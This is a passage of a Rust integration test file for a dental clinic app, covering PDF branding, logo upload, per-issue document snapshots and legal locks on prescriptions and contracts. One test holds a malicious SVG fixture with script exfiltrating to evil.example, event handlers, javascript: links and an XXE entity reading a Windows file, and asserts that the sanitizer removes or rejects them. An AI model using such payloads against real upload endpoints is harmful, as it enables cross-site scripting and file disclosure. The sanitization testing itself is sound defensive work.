//! Testes de integração do Lote 9: artes/papelarias de PDF editáveis, branding, logo seguro,
//! snapshot imutável por emissão, travas legais (Notificação B azul e rubricas de Contrato em
//! qualquer preset), avisos de contraste/opacidade/marcadores, backup v2 com
//! `data/assets/branding/`, RBAC e PDF do orçamento.

use base64::Engine;
use chrono::{DateTime, TimeZone, Utc};
use odontoclinic_application::ports::{IssuedDocumentRecord, StoragePort};
use odontoclinic_application::security::crypto::{sha256_hex, KdfParams};
use odontoclinic_application::AppCore;
use odontoclinic_domain::ports::Clock;
use odontoclinic_infrastructure::{PortablePaths, SqliteStorage};
use odontoclinic_shared::document_art::{
    ArtTheme, ArtThemeSnapshot, DocumentArtImportInput, DocumentArtOverride, DocumentArtOverrideInput,
    DocumentArtSaveInput, DocumentArtTestPdfInput, BrandingLogoUploadInput, ART_LOGO_MAX_BYTES,
};
use odontoclinic_shared::dto::*;
use odontoclinic_shared::error::codes;
use parking_lot::Mutex;
use serde_json::json;
use std::sync::Arc;
use uuid::Uuid;

const ADMIN_PW: &str = "SenhaInicial123";
const RECEPCAO_PW: &str = "Recepcao1234";
const DENTISTA_PW: &str = "Dentista1234";
/// PNG 1x1 RGBA válido (decodificável pelo motor PDF).
const PNG_B64: &str = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==";
const PNG_DATA_URL: &str = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==";
const ALL_PRESETS: [&str; 5] = [
    "editorial_clinico",
    "classico_institucional",
    "botanico_suave",
    "boutique_terracota",
    "economico_pb",
];

struct FakeClock {
    now: Mutex<DateTime<Utc>>,
}

impl FakeClock {
    fn new() -> Arc<Self> {
        Arc::new(Self {
            now: Mutex::new(Utc.with_ymd_and_hms(2099, 1, 15, 12, 0, 0).unwrap()),
        })
    }
}

impl Clock for FakeClock {
    fn now_utc(&self) -> DateTime<Utc> {
        *self.now.lock()
    }
}

struct Fixture {
    _tmp: tempfile::TempDir,
    core: AppCore,
    storage: Arc<SqliteStorage>,
    paths: PortablePaths,
    dentist_id: String,
    adult: String,
    proc1: String,
}

fn dentist_input(nome: &str) -> DentistInput {
    DentistInput {
        id: None,
        nome: nome.into(),
        cro_numero: "12345".into(),
        cro_uf: "SP".into(),
        especialidade: "Odontologia".into(),
        telefone: "".into(),
        email: "".into(),
        agenda_color: "#2563EB".into(),
        default_commission_bps: 3000,
        commission_basis: "CASH".into(),
        deduct_lab_fee: false,
        deduct_card_fee: false,
        active: true,
    }
}

fn patient_input(name: &str, cpf: &str, birth: &str) -> PatientInput {
    PatientInput {
        id: None,
        nome_completo: name.into(),
        nome_social: "".into(),
        cpf: cpf.into(),
        rg: "12.345.678-9".into(),
        data_nascimento: birth.into(),
        sexo: "".into(),
        estado_civil: "".into(),
        profissao: "".into(),
        telefone: "(11) 3333-4444".into(),
        whatsapp: "(11) 98765-4321".into(),
        email: "paciente@exemplo.com".into(),
        cep: "01310-100".into(),
        logradouro: "Av. Paulista".into(),
        numero: "1000".into(),
        complemento: "Sala 5".into(),
        bairro: "Bela Vista".into(),
        cidade: "São Paulo".into(),
        uf: "SP".into(),
        responsavel_nome: "".into(),
        responsavel_cpf: "".into(),
        responsavel_telefone: "".into(),
        price_table_id: None,
        origem: "".into(),
        notas_administrativas: "".into(),
    }
}

fn setup_fixture() -> Fixture {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path().join("Portatil Fase 9");
    let paths = PortablePaths::new(root);
    paths.ensure_dirs().unwrap();
    let storage = Arc::new(SqliteStorage::new(paths.clone()));
    let clock = FakeClock::new();
    let core = AppCore::new(storage.clone(), clock.clone(), KdfParams::TESTING);
    core.setup(SetupInput {
        clinic_name: "Clínica Sorriso".into(),
        admin_name: "Dra. Ana Administradora".into(),
        username: "admin".into(),
        password: ADMIN_PW.into(),
        load_demo_data: false,
    })
    .unwrap();
    core.login(LoginInput {
        username: "admin".into(),
        password: ADMIN_PW.into(),
    })
    .unwrap();

    let mut clinic = core.get_clinic_settings().unwrap();
    clinic.razao_social = "Clínica Sorriso Ltda".into();
    clinic.nome_fantasia = "Clínica Sorriso".into();
    clinic.cnpj_cpf = "11.222.333/0001-81".into();
    clinic.telefone = "(11) 3456-7890".into();
    clinic.email = "contato@clinicasorriso.com.br".into();
    clinic.rodape_pdf = "Clínica Sorriso — Av. Paulista, 1000 — (11) 3456-7890".into();
    clinic.cor_pdf_hex = "#0D9488".into();
    clinic.endereco.logradouro = "Av. Paulista".into();
    clinic.endereco.numero = "1000".into();
    clinic.endereco.bairro = "Bela Vista".into();
    clinic.endereco.cidade = "São Paulo".into();
    clinic.endereco.uf = "SP".into();
    clinic.endereco.cep = "01310-100".into();
    let _ = core.update_clinic_settings(clinic).unwrap();

    core.clinic_cfo_save(ClinicCfoDto {
        entity_type: "PJ".into(),
        professional_name: "Dra. Beatriz Souza".into(),
        professional_cro_numero: "12345".into(),
        professional_cro_uf: "SP".into(),
        epao_cro_registration: "EPAO-123".into(),
        cnes: "1234567".into(),
        rt_name: "Dra. Beatriz Souza".into(),
        rt_cro_numero: "12345".into(),
        rt_cro_uf: "SP".into(),
        extra: json!({}),
    })
    .unwrap();

    let dentist_id = core.save_dentist(dentist_input("Dra. Beatriz Souza")).unwrap().id;
    let adult = core
        .save_patient(patient_input("Maria da Silva Santos", "111.444.777-35", "1990-05-20"))
        .unwrap()
        .id;

    let tables = core.list_price_tables().unwrap();
    let table = tables
        .iter()
        .find(|t| t.is_default)
        .or_else(|| tables.iter().find(|t| t.active))
        .expect("tabela de preços padrão deve existir")
        .clone();
    let proc1 = core
        .list_procedures(false)
        .unwrap()
        .into_iter()
        .find(|p| p.active)
        .expect("procedimento padrão deve existir")
        .id;
    core.upsert_price_table_item(PriceTableItemInput {
        table_id: table.id.clone(),
        procedure_id: proc1.clone(),
        price_cents: 15_000,
        lab_cost_cents: Some(2_000),
        commission_override_bps: None,
        active: true,
    })
    .unwrap();

    core.create_user(CreateUserInput {
        display_name: "Carla Recepção".into(),
        username: "carla".into(),
        role: "RECEPCAO".into(),
        dentist_id: None,
        password: RECEPCAO_PW.into(),
    })
    .unwrap();
    core.create_user(CreateUserInput {
        display_name: "Dra. Beatriz".into(),
        username: "beatriz".into(),
        role: "DENTISTA".into(),
        dentist_id: Some(dentist_id.clone()),
        password: DENTISTA_PW.into(),
    })
    .unwrap();

    Fixture {
        _tmp: tmp,
        core,
        storage,
        paths,
        dentist_id,
        adult,
        proc1,
    }
}

fn switch_to(core: &AppCore, username: &str, password: &str) {
    core.lock().unwrap();
    core.login(LoginInput {
        username: username.into(),
        password: password.into(),
    })
    .unwrap();
}

fn b64(bytes: &[u8]) -> String {
    base64::engine::general_purpose::STANDARD.encode(bytes)
}

fn decode_pdf(dto: &IssuedDocumentPdfDto) -> Vec<u8> {
    base64::engine::general_purpose::STANDARD
        .decode(dto.pdf_base64.as_bytes())
        .unwrap()
}

fn decode_artifact(dto: &PdfArtifactDto) -> Vec<u8> {
    base64::engine::general_purpose::STANDARD
        .decode(dto.pdf_base64.as_bytes())
        .unwrap()
}

fn contains_text(pdf: &[u8], text: &str) -> bool {
    odontoclinic_application::pdf::pdf_contains_text(pdf, text)
}

fn count_ascii(pdf: &[u8], text: &str) -> usize {
    let needle = text.as_bytes();
    if needle.is_empty() {
        return 0;
    }
    pdf.windows(needle.len()).filter(|w| *w == needle).count()
}

fn save_theme(
    core: &AppCore,
    theme: ArtTheme,
    logo: Option<&str>,
    alt: Option<&str>,
) -> DocumentArtStateDto {
    core.save_document_art(DocumentArtSaveInput {
        theme,
        logo_asset_id: logo.map(str::to_string),
        logo_alt_asset_id: alt.map(str::to_string),
    })
    .unwrap()
}

fn upload_png(core: &AppCore) -> BrandingAssetDto {
    core.upload_branding_logo(BrandingLogoUploadInput {
        file_name: "logo.png".into(),
        mime_type: "image/png".into(),
        data_base64: PNG_B64.into(),
    })
    .unwrap()
}

fn upload_svg(core: &AppCore, svg: &[u8]) -> BrandingAssetDto {
    core.upload_branding_logo(BrandingLogoUploadInput {
        file_name: "logo.svg".into(),
        mime_type: "image/svg+xml".into(),
        data_base64: b64(svg),
    })
    .unwrap()
}

fn prescription_template(core: &AppCore) -> DocumentTemplateDto {
    core.list_document_templates(Some("PRESCRIPTION"), false)
        .unwrap()
        .into_iter()
        .find(|t| t.is_default)
        .or_else(|| {
            core.list_document_templates(Some("PRESCRIPTION"), false)
                .unwrap()
                .into_iter()
                .next()
        })
        .expect("modelo padrão de receituário deve existir")
}

fn issue_prescription(core: &AppCore, patient_id: &str, dentist_id: &str) -> IssuedDocumentDto {
    let template = prescription_template(core);
    core.issue_document(DocumentIssueInput {
        patient_id: patient_id.to_string(),
        template_id: template.id.clone(),
        dentist_id: Some(dentist_id.to_string()),
        appointment_id: None,
        variables: [
            ("medicamentos".to_string(), "Paracetamol 750 mg — 1 comprimido a cada 8 horas por 3 dias.".to_string()),
            ("orientacoes".to_string(), "Tomar após as refeições.".to_string()),
        ]
        .into_iter()
        .collect(),
        signed_mode: "PAPER".into(),
        signature_data: String::new(),
        allergy_acknowledged: false,
    })
    .unwrap()
}

fn save_annex(core: &AppCore, patient_id: &str, dentist_id: &str, annex_type: &str, payload: serde_json::Value) -> CfoAnnexDto {
    core.save_cfo_annex(CfoAnnexInput {
        id: None,
        patient_id: patient_id.to_string(),
        dentist_id: Some(dentist_id.to_string()),
        annex_type: annex_type.to_string(),
        title: String::new(),
        payload,
    })
    .unwrap()
}

fn issue_annex_paper(core: &AppCore, annex_id: &str, two_copies: bool) -> CfoAnnexDto {
    core.issue_cfo_annex(CfoAnnexIssueInput {
        id: annex_id.to_string(),
        signed_mode: "PAPER".into(),
        signature_data: String::new(),
        patient_signature_data: String::new(),
        signer_type: "PATIENT".into(),
        signer_name: String::new(),
        signer_document: String::new(),
        witness_name: String::new(),
        witness_document: String::new(),
        fingerprint_collected: false,
        two_copies,
        allergy_acknowledged: false,
    })
    .unwrap()
}

fn notificacao_b_payload() -> serde_json::Value {
    json!({
        "prescription_type": "CONTROLE_ESPECIAL",
        "items": [{
            "medication": "Clonazepam 2 mg",
            "presentation": "Comprimidos",
            "quantity": "1 caixa (30 comprimidos)",
            "posology": "Tomar 1 comprimido à noite por 7 dias."
        }],
        "instructions": "Não dirigir após o uso. Retornar em 7 dias.",
        "date": "2026-12-30"
    })
}

fn contract_payload() -> serde_json::Value {
    json!({
        "object": "Tratamento restaurador e endodôntico",
        "procedures": "Restauração em 16; endodontia em 16",
        "payment_terms": "Entrada de 30% + 3 parcelas mensais",
        "total_value_cents": 150000,
        "fine_percent_bps": 200,
        "interest_percent_bps_month": 100,
        "deadline_days": 30,
        "guarantee_days": 90,
        "forum_city": "São Paulo/SP",
        "witnesses": [{ "name": "José Testemunha", "document": "444.555.666-19" }],
        "date": "2026-12-30"
    })
}

fn issue_contract_screen(core: &AppCore, patient_id: &str, dentist_id: &str) -> (CfoAnnexDto, IssuedDocumentPdfDto) {
    let annex = save_annex(core, patient_id, dentist_id, "CONTRACT", contract_payload());
    let issued = core
        .issue_cfo_annex(CfoAnnexIssueInput {
            id: annex.id.clone(),
            signed_mode: "SCREEN".into(),
            signature_data: PNG_DATA_URL.into(),
            patient_signature_data: PNG_DATA_URL.into(),
            signer_type: "PATIENT".into(),
            signer_name: "Maria da Silva Santos".into(),
            signer_document: "111.444.777-35".into(),
            witness_name: String::new(),
            witness_document: String::new(),
            fingerprint_collected: false,
            two_copies: true,
            allergy_acknowledged: false,
        })
        .unwrap();
    let doc_id = issued.issued_document_id.clone().expect("contrato emitido deve gerar documento");
    let pdf = core.document_pdf(&doc_id).unwrap();
    (issued, pdf)
}

fn issued_record(fx: &Fixture, doc_id: &str) -> IssuedDocumentRecord {
    fx.storage
        .find_issued_document_by_id(Uuid::parse_str(doc_id).unwrap())
        .unwrap()
        .expect("documento emitido deve existir")
}

fn snapshot_of(record: &IssuedDocumentRecord) -> ArtThemeSnapshot {
    let raw = record.theme_snapshot_json.as_deref().expect("snapshot de arte deve estar gravado");
    serde_json::from_str::<ArtThemeSnapshot>(raw).expect("snapshot de arte deve ser JSON válido")
}

// ---------------------------------------------------------------------------
// 1) Upload seguro de logo: SVG malicioso sanitizado, persistência e fallback
// ---------------------------------------------------------------------------

#[test]
fn svg_logo_is_sanitized_persisted_and_removal_falls_back_to_emblem_or_monogram() {
    let fx = setup_fixture();

    let malicious_svg = br##"<?xml version="1.0" encoding="UTF-8"?>
    <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 100 60" width="100" height="60" onload="alert('xss')">
      <script type="text/javascript">fetch('https://evil.example/steal')</script>
      <foreignObject width="20" height="20"><body xmlns="http://www.w3.org/1999/xhtml">iframe</body></foreignObject>
      <a xlink:href="https://evil.example/phish" onclick="steal()"><rect width="20" height="20" fill="#0F5257"/></a>
      <image href="http://evil.example/pixel.png" width="5" height="5"/>
      <use href="javascript:alert(1)"/>
      <rect x="1" y="1" width="10" height="10" style="fill:url(https://evil.example/a.svg)"/>
      <circle cx="50" cy="30" r="18" fill="#1B7A80"/>
    </svg>"##;
    let asset = upload_svg(&fx.core, malicious_svg);
    assert_eq!(asset.mime_type, "image/svg+xml");
    assert_eq!((asset.width, asset.height), (100, 60));
    assert!(asset.file_name.ends_with(".svg"));
    assert_eq!(asset.file_name, format!("{}.svg", asset.id));
    assert_eq!(asset.relative_path, asset.file_name);
    assert_eq!(asset.created_at, "2099-01-15T12:00:00Z");

    // Arquivo persistido em data/assets/branding/<uuid>.svg com metadados coerentes.
    let file_path = fx.paths.branding_dir.join(&asset.relative_path);
    assert!(file_path.is_file(), "logo deve ser gravado em data/assets/branding/");
    let stored = std::fs::read(&file_path).unwrap();
    assert_eq!(stored.len() as i64, asset.size_bytes);
    assert_eq!(sha256_hex(&stored), asset.sha256);
    let text = String::from_utf8(stored.clone()).unwrap();
    let lower = text.to_lowercase();
    assert!(!lower.contains("<script"), "script deve ser removido do SVG");
    assert!(!lower.contains("foreignobject"), "foreignObject deve ser removido do SVG");
    assert!(!lower.contains("onload"), "atributos on* devem ser removidos");
    assert!(!lower.contains("onclick"), "atributos on* devem ser removidos");
    assert!(!lower.contains("javascript:"), "javascript: deve ser removido");
    assert!(!lower.contains("https://"), "URLs externas https devem ser removidas");
    assert!(!lower.contains("http://evil"), "URLs externas http devem ser removidas");
    assert!(lower.contains("circle"), "elemento vetorial seguro deve permanecer");
    assert!(lower.contains("#1b7a80"), "cor segura deve permanecer");

    let record = fx.storage.find_branding_asset_by_id(Uuid::parse_str(&asset.id).unwrap()).unwrap().unwrap();
    assert_eq!(record.relative_path, asset.relative_path);
    assert_eq!(record.sha256, asset.sha256);
    assert_eq!(fx.storage.read_branding_asset(&asset.relative_path).unwrap(), stored);

    // Rejeições de segurança: MIME divergente do conteúdo, formato não permitido e > 5 MB.
    let mismatch = fx
        .core
        .upload_branding_logo(BrandingLogoUploadInput {
            file_name: "logo.png".into(),
            mime_type: "image/jpeg".into(),
            data_base64: PNG_B64.into(),
        })
        .unwrap_err();
    assert_eq!(mismatch.code, codes::VALIDATION);
    let gif = fx
        .core
        .upload_branding_logo(BrandingLogoUploadInput {
            file_name: "logo.gif".into(),
            mime_type: "image/gif".into(),
            data_base64: b64(b"GIF89a...."),
        })
        .unwrap_err();
    assert_eq!(gif.code, codes::VALIDATION);
    let huge = fx
        .core
        .upload_branding_logo(BrandingLogoUploadInput {
            file_name: "grande.png".into(),
            mime_type: "image/png".into(),
            data_base64: b64(&vec![0u8; ART_LOGO_MAX_BYTES + 1]),
        })
        .unwrap_err();
    assert_eq!(huge.code, codes::VALIDATION);
    // XML malformado / raiz não-SVG / entidade XML são rejeitados.
    let broken_svg = upload_err(&fx.core, "<svg xmlns=\"http://www.w3.org/2000/svg\"><script>x</script>", "image/svg+xml");
    assert_eq!(broken_svg, codes::VALIDATION);
    let not_svg = upload_err(&fx.core, "<html><body>não é svg</body></html>", "image/svg+xml");
    assert_eq!(not_svg, codes::VALIDATION);
    let entity_svg = upload_err(
        &fx.core,
        "<!DOCTYPE svg [<!ENTITY xxe SYSTEM \"file:///c:/windows/win.ini\">]><svg xmlns=\"http://www.w3.org/2000/svg\">&xxe;</svg>",
        "image/svg+xml",
    );
    assert_eq!(entity_svg, codes::VALIDATION);

    // Tema com logo + fallback configurado.
    let mut theme = ArtTheme::preset("editorial_clinico").unwrap();
    theme.header.fallback = "MONOGRAM".into();
    let state = save_theme(&fx.core, theme.clone(), Some(&asset.id), Some(&asset.id));
    assert_eq!(state.logo_asset_id.as_deref(), Some(asset.id.as_str()));
    assert_eq!(state.logo_alt_asset_id.as_deref(), Some(asset.id.as_str()));
    assert_eq!(state.assets.len(), 1);
    let data_url = fx.core.branding_asset_data_url(&asset.id).unwrap();
    assert!(data_url.starts_with("data:image/svg+xml;base64,"));

    // PDF de teste com logo rasterizado incorporado (XObject de imagem).
    let with_logo = fx
        .core
        .generate_document_art_test_pdf(DocumentArtTestPdfInput {
            doc_type: "RECEITA_SIMPLES".into(),
            page_format: None,
        })
        .unwrap();
    let with_logo_bytes = decode_artifact(&with_logo);
    assert!(with_logo_bytes.starts_with(b"%PDF-"));
    assert!(contains_text(&with_logo_bytes, "Maria Clara de Almeida"));
    assert!(contains_text(&with_logo_bytes, "Clínica Sorriso"));
    // O logo é anexado como imagem RGB + SMask; a marca d'água padrão é vetorial.
    assert!(count_ascii(&with_logo_bytes, "/Subtype /Image") >= 1);
    assert_eq!(with_logo.page_count, 1);

    // Remover logo limpa a seleção no perfil, mantém o asset para auditoria e usa o fallback.
    let mut emblem_theme = theme.clone();
    emblem_theme.header.fallback = "EMBLEM".into();
    let removed = save_theme(&fx.core, emblem_theme, None, None);
    assert!(removed.logo_asset_id.is_none());
    assert!(removed.logo_alt_asset_id.is_none());
    assert_eq!(removed.assets.len(), 1, "asset permanece armazenado para auditoria");
    assert!(file_path.is_file());
    // Tema sem logo e com estilo de marca d'água "LOGO" não quebra: cai no emblema vetorial.
    let mut wm_logo = removed.theme.clone();
    wm_logo.watermark.style = "LOGO".into();
    save_theme(&fx.core, wm_logo, None, None);

    let monogram_fallback = fx
        .core
        .generate_document_art_test_pdf(DocumentArtTestPdfInput {
            doc_type: "RECEITA_SIMPLES".into(),
            page_format: None,
        })
        .unwrap();
    let fallback_bytes = decode_artifact(&monogram_fallback);
    assert!(fallback_bytes.starts_with(b"%PDF-"));
    assert!(contains_text(&fallback_bytes, "Maria Clara de Almeida"));
    // Sem logo não há XObject de imagem (emblema/monograma são vetoriais).
    assert_eq!(count_ascii(&fallback_bytes, "/Subtype /Image"), 0);
}

fn upload_err(core: &AppCore, svg: &str, mime: &str) -> String {
    let err = core
        .upload_branding_logo(BrandingLogoUploadInput {
            file_name: "logo.svg".into(),
            mime_type: mime.into(),
            data_base64: b64(svg.as_bytes()),
        })
        .unwrap_err();
    err.code
}

#[test]
fn logo_reference_must_exist_and_fallback_variants_render() {
    let fx = setup_fixture();

    // Referência a asset inexistente é rejeitada na validação.
    let mut theme = ArtTheme::preset("editorial_clinico").unwrap();
    let fake_id = Uuid::new_v4().to_string();
    let err = fx
        .core
        .save_document_art(DocumentArtSaveInput {
            theme: theme.clone(),
            logo_asset_id: Some(fake_id.clone()),
            logo_alt_asset_id: None,
        })
        .unwrap_err();
    assert_eq!(err.code, codes::VALIDATION);
    assert!(err.message.contains("não encontrado") || err.message.contains("nao encontrado"));

    // Fallback por emblema e por monograma, sem logo algum.
    for fallback in ["EMBLEM", "MONOGRAM"] {
        theme.header.fallback = fallback.into();
        save_theme(&fx.core, theme.clone(), None, None);
        let artifact = fx
            .core
            .generate_document_art_test_pdf(DocumentArtTestPdfInput {
                doc_type: "ATESTADOS_DECLARACOES".into(),
                page_format: Some("A4".into()),
            })
            .unwrap();
        let bytes = decode_artifact(&artifact);
        assert!(bytes.starts_with(b"%PDF-"));
        assert!(contains_text(&bytes, "Maria Clara de Almeida"));
        assert_eq!(count_ascii(&bytes, "/Subtype /Image"), 0);
    }

    // Sem logo, o fallback selecionado fica registrado no snapshot de um documento emitido.
    let issued = issue_prescription(&fx.core, &fx.adult, &fx.dentist_id);
    let record = issued_record(&fx, &issued.id);
    let snap = snapshot_of(&record);
    assert_eq!(snap.theme.header.fallback, "MONOGRAM");
    assert!(snap.logo.is_none());
    assert!(snap.watermark_logo.is_none());
    assert!(record.logo_asset_sha256.is_none());
}

// ---------------------------------------------------------------------------
// 2) Snapshot imutável: mudar tema/logo não altera o documento já emitido
// ---------------------------------------------------------------------------

#[test]
fn issued_document_snapshot_and_pdf_are_immutable_after_theme_and_logo_changes() {
    let fx = setup_fixture();
    let logo = upload_png(&fx.core);
    assert_eq!(logo.mime_type, "image/png");
    assert_eq!((logo.width, logo.height), (1, 1));
    assert_eq!(logo.file_name, format!("{}.png", logo.id));

    let mut theme = ArtTheme::preset("editorial_clinico").unwrap();
    theme.rubrica_text = "Rubrica Dra. Beatriz".into();
    theme.watermark.style = "LOGO".into();
    let state = save_theme(&fx.core, theme.clone(), Some(&logo.id), Some(&logo.id));
    assert_eq!(state.logo_asset_id.as_deref(), Some(logo.id.as_str()));

    let issued_old = issue_prescription(&fx.core, &fx.adult, &fx.dentist_id);
    let old_record_before = issued_record(&fx, &issued_old.id);
    let old_snapshot_json = old_record_before.theme_snapshot_json.clone().expect("snapshot deve existir");
    let old_snapshot = snapshot_of(&old_record_before);
    assert_eq!(old_snapshot.doc_type, "RECEITA_SIMPLES");
    assert_eq!(old_snapshot.format, "A5");
    assert_eq!(old_snapshot.theme.preset_id, "editorial_clinico");
    let snap_logo = old_snapshot.logo.as_ref().expect("snapshot deve registrar o logo usado");
    assert_eq!(snap_logo.asset_id, logo.id);
    assert_eq!(snap_logo.sha256, logo.sha256);
    assert_eq!(snap_logo.mime_type, "image/png");
    let snap_wm = old_snapshot.watermark_logo.as_ref().expect("marca d'água em logo deve ser registrada");
    assert_eq!(snap_wm.sha256, logo.sha256);
    assert!(old_snapshot.legal_locks.iter().any(|l| l.contains("Receita")));
    assert!(old_snapshot.legal_locks.iter().any(|l| l.contains("Identificação")));
    assert_eq!(old_record_before.logo_asset_sha256.as_deref(), Some(logo.sha256.as_str()));
    assert_eq!(old_snapshot.generated_at_utc, "2099-01-15T12:00:00Z");
    assert_eq!(old_snapshot.schema, 1);

    let old_pdf_before = fx.core.document_pdf(&issued_old.id).unwrap();
    let old_pdf_bytes = decode_pdf(&old_pdf_before);
    assert!(old_pdf_bytes.starts_with(b"%PDF-"));
    assert!(contains_text(&old_pdf_bytes, "Maria da Silva Santos"));
    assert!(contains_text(&old_pdf_bytes, "Clínica Sorriso"));
    assert!(count_ascii(&old_pdf_bytes, "/Subtype /Image") >= 1, "logo e marca d'água em imagem devem estar no PDF");

    // Mudanças posteriores no tema global e remoção do logo.
    let logo2 = upload_png(&fx.core);
    let mut new_theme = ArtTheme::preset("economico_pb").unwrap();
    new_theme.colors.primary = "#7C3AED".into();
    new_theme.watermark.show = false;
    save_theme(&fx.core, new_theme, Some(&logo2.id), None);

    // O documento já emitido permanece idêntico: snapshot, hash do logo e bytes do PDF.
    let old_record_after = issued_record(&fx, &issued_old.id);
    assert_eq!(old_record_after.theme_snapshot_json.as_deref(), Some(old_snapshot_json.as_str()));
    assert_eq!(old_record_after.logo_asset_sha256.as_deref(), Some(logo.sha256.as_str()));
    assert_eq!(old_record_after.pdf_sha256, old_record_before.pdf_sha256);
    let old_pdf_after = fx.core.document_pdf(&issued_old.id).unwrap();
    assert_eq!(old_pdf_after.pdf_base64, old_pdf_before.pdf_base64);
    assert_eq!(
        odontoclinic_application::security::crypto::sha256_hex(&decode_pdf(&old_pdf_after)),
        old_record_before.pdf_sha256
    );

    // Uma nova emissão usa o tema/logo atuais e grava outro snapshot.
    // (A receita usa o modelo padrão; o tema Econômico P&B é aplicado.)
    let issued_new = issue_prescription(&fx.core, &fx.adult, &fx.dentist_id);
    assert_ne!(issued_new.id, issued_old.id);
    let new_record = issued_record(&fx, &issued_new.id);
    let new_snapshot = snapshot_of(&new_record);
    assert_eq!(new_snapshot.theme.preset_id, "economico_pb");
    assert_eq!(new_snapshot.theme.colors.primary, "#7C3AED");
    assert!(!new_snapshot.theme.watermark.show);
    assert_eq!(new_snapshot.logo.as_ref().map(|l| l.sha256.as_str()), Some(logo2.sha256.as_str()));
    assert_eq!(new_record.logo_asset_sha256.as_deref(), Some(logo2.sha256.as_str()));
    assert_ne!(new_record.theme_snapshot_json.as_deref(), Some(old_snapshot_json.as_str()));
    let new_pdf = fx.core.document_pdf(&issued_new.id).unwrap();
    assert_ne!(new_pdf.pdf_sha256, old_pdf_before.pdf_sha256);

    // Documento emitido não pode ser alterado (imutabilidade no banco).
    assert_eq!(
        fx.storage
            .find_issued_document_by_id(Uuid::parse_str(&issued_old.id).unwrap())
            .unwrap()
            .unwrap()
            .pdf_sha256,
        old_record_before.pdf_sha256
    );
}

// ---------------------------------------------------------------------------
// 3) Travas legais: Notificação B azul + rubricas de Contrato em qualquer preset
// ---------------------------------------------------------------------------

#[test]
fn notificacao_b_blue_and_contract_rubrics_hold_for_every_preset() {
    let fx = setup_fixture();

    for (idx, preset_id) in ALL_PRESETS.iter().enumerate() {
        let mut theme = ArtTheme::preset(preset_id).unwrap();
        // Mesmo forçando cores quentes e desligando elementos no tema global...
        theme.colors.primary = "#DC2626".into();
        theme.colors.primary_light = "#EF4444".into();
        theme.colors.secondary = "#FCA5A5".into();
        theme.colors.tint = "#FEF2F2".into();
        theme.colors.tint_strong = "#FEE2E2".into();
        theme.colors.border = "#FECACA".into();
        theme.header.curves = false;
        theme.watermark.show = false;
        save_theme(&fx.core, theme, None, None);

        if idx == 0 {
            // Sobrescrita tenta trocar selo e desligar marca d'água — travas legais prevalecem.
            fx.core
                .save_document_art_override(DocumentArtOverrideInput {
                    doc_type: "NOTIFICACAO_B".into(),
                    doc_override: DocumentArtOverride {
                        custom_title: Some("Receita Controlada — {{paciente.nome}}".into()),
                        seal_text: Some("Selo Livre".into()),
                        show_watermark: Some(false),
                        ..Default::default()
                    },
                })
                .unwrap();
            // Formato A5 não é permitido para Notificação B (norma força A4).
            let bad_format = fx
                .core
                .save_document_art_override(DocumentArtOverrideInput {
                    doc_type: "NOTIFICACAO_B".into(),
                    doc_override: DocumentArtOverride {
                        page_format: Some("A5".into()),
                        ..Default::default()
                    },
                })
                .unwrap_err();
            assert_eq!(bad_format.code, codes::VALIDATION);
        }

        // ---- Notificação de Receita B ----
        let notif = save_annex(
            &fx.core,
            &fx.adult,
            &fx.dentist_id,
            "PRESCRIPTION",
            notificacao_b_payload(),
        );
        let issued = issue_annex_paper(&fx.core, &notif.id, false);
        assert_eq!(issued.payload["_issue"]["two_copies"], true, "Notificação B sempre em 2 vias ({preset_id})");
        let doc_id = issued.issued_document_id.clone().expect("Notificação B deve gerar documento");
        let pdf = fx.core.document_pdf(&doc_id).unwrap();
        assert_eq!(pdf.page_count, 2, "Notificação B deve ter exatamente 2 vias ({preset_id})");
        let bytes = decode_pdf(&pdf);
        assert!(contains_text(&bytes, "NOTIFICAÇÃO DE RECEITA B"), "preset {preset_id}");
        assert!(contains_text(&bytes, "SNCR"), "aviso do talonário SNCR ausente em {preset_id}");
        assert!(contains_text(&bytes, "1ª via - Retenção pela Farmácia"), "rótulo da 1ª via ausente em {preset_id}");
        assert!(contains_text(&bytes, "2ª via Paciente"), "rótulo da 2ª via ausente em {preset_id}");

        let record = issued_record(&fx, &doc_id);
        let snap = snapshot_of(&record);
        assert_eq!(snap.doc_type, "NOTIFICACAO_B");
        assert_eq!(snap.format, "A4", "Notificação B é sempre A4 ({preset_id})");
        assert_eq!(snap.theme.preset_id, *preset_id);
        // Paleta azul fixa, independentemente do preset e das cores forçadas.
        assert_eq!(snap.theme.colors.primary, "#1E3A8A");
        assert_eq!(snap.theme.colors.primary_light, "#2563EB");
        assert_eq!(snap.theme.colors.secondary, "#93C5FD");
        assert_eq!(snap.theme.colors.tint, "#EFF6FF");
        assert_eq!(snap.theme.colors.tint_strong, "#DBEAFE");
        assert_eq!(snap.theme.colors.border, "#BFDBFE");
        assert_eq!(snap.seal, "NOTIFICAÇÃO DE RECEITA B");
        assert!(snap.legal_locks.iter().any(|l| l.contains("paleta azul fixa")), "trava azul ausente");
        assert!(snap.legal_locks.iter().any(|l| l.contains("1ª via - Retenção pela Farmácia")));
        if idx == 0 {
            // Textos de sobrescrita ainda funcionam (título), mas o selo legal prevalece.
            assert_eq!(snap.title, "Receita Controlada — Maria da Silva Santos");
            // O título aparece resolvido no PDF, sem marcadores crus.
            assert!(contains_text(&bytes, "Receita Controlada"));
            assert!(!contains_text(&bytes, "{{"));
        }

        // ---- Contrato: rubricas em todas as páginas, em qualquer preset ----
        let (_contract, contract_pdf) = issue_contract_screen(&fx.core, &fx.adult, &fx.dentist_id);
        assert!(
            contract_pdf.page_count >= 2,
            "contrato em 2 vias deve ter ao menos 2 páginas ({preset_id})"
        );
        let contract_bytes = decode_pdf(&contract_pdf);
        let contratante = count_ascii(&contract_bytes, "Rubrica Contratante");
        let contratada = count_ascii(&contract_bytes, "Rubrica Contratada");
        assert_eq!(
            contratante, contract_pdf.page_count as usize,
            "cada página do contrato deve ter 'Rubrica Contratante' (preset {preset_id})"
        );
        assert_eq!(
            contratada, contract_pdf.page_count as usize,
            "cada página do contrato deve ter 'Rubrica Contratada' (preset {preset_id})"
        );
        let contract_doc_id = _contract.issued_document_id.as_deref().unwrap();
